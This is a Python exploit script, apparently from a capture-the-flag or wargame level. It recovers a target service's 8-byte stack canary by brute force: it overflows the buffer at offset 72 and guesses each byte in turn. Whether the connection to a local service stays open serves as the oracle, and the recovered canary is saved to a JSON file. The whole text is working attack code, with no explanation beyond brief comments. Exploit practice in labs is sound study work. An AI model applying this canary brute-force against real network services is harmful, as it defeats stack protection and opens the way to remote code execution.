#!/usr/bin/env python3
import socket, time, json, sys
from pathlib import Path
HOST, PORT = '127.0.0.1', 4243
OFFSET = 72
PROMPT = b"you've gotten into:"

def oracle(payload):
    # returns 'ALIVE' / 'DEAD' / 'ERR'
    try:
        s=socket.create_connection((HOST,PORT),2)
    except OSError:
        return 'ERR'
    s.settimeout(1.2)
    # read greeting
    buf=b''
    try:
        while PROMPT not in buf:
            x=s.recv(4096)
            if not x: s.close(); return 'ERR'
            buf+=x
    except (socket.timeout,OSError):
        s.close(); return 'ERR'
    try:
        s.sendall(payload)
    except OSError:
        s.close(); return 'DEAD'
    # read response window
    buf=b''
    s.settimeout(0.8); end=time.monotonic()+0.8
    try:
        while time.monotonic()<end:
            s.settimeout(max(0.05,end-time.monotonic()))
            x=s.recv(4096)
            if not x: break      # closed => dead
            buf+=x
            if PROMPT in buf: break
    except socket.timeout:
        pass
    except OSError:
        pass
    s.close()
    return 'ALIVE' if PROMPT in buf else 'DEAD'

def is_alive(payload):
    # confirm ALIVE robustly (handle transient ERR)
    for _ in range(6):
        r=oracle(payload)
        if r=='ALIVE': return True
        if r=='DEAD': return False
        time.sleep(0.3)   # ERR: retry
    return False

canary=b''
for i in range(8):
    rng=[0x00] if i==0 else range(256)
    found=None
    for b in rng:
        pay=b'A'*OFFSET+canary+bytes([b])
        if is_alive(pay):
            # confirm twice more to avoid false positive
            if is_alive(pay) and is_alive(pay):
                found=b; break
    if found is None:
        print(f"[FAIL] byte {i+1}/8 no match (prefix {canary.hex()})",flush=True)
        sys.exit(1)
    canary+=bytes([found])
    print(f"[+] byte {i+1}/8 = {found:02x}  prefix={canary.hex()}",flush=True)

print("[CANARY]",canary.hex(),flush=True)
Path("/home/level00/override/run/canary_691.json").write_text(
    json.dumps({'offset':OFFSET,'canary':canary.hex()})+"\n")
print("[saved]",flush=True)
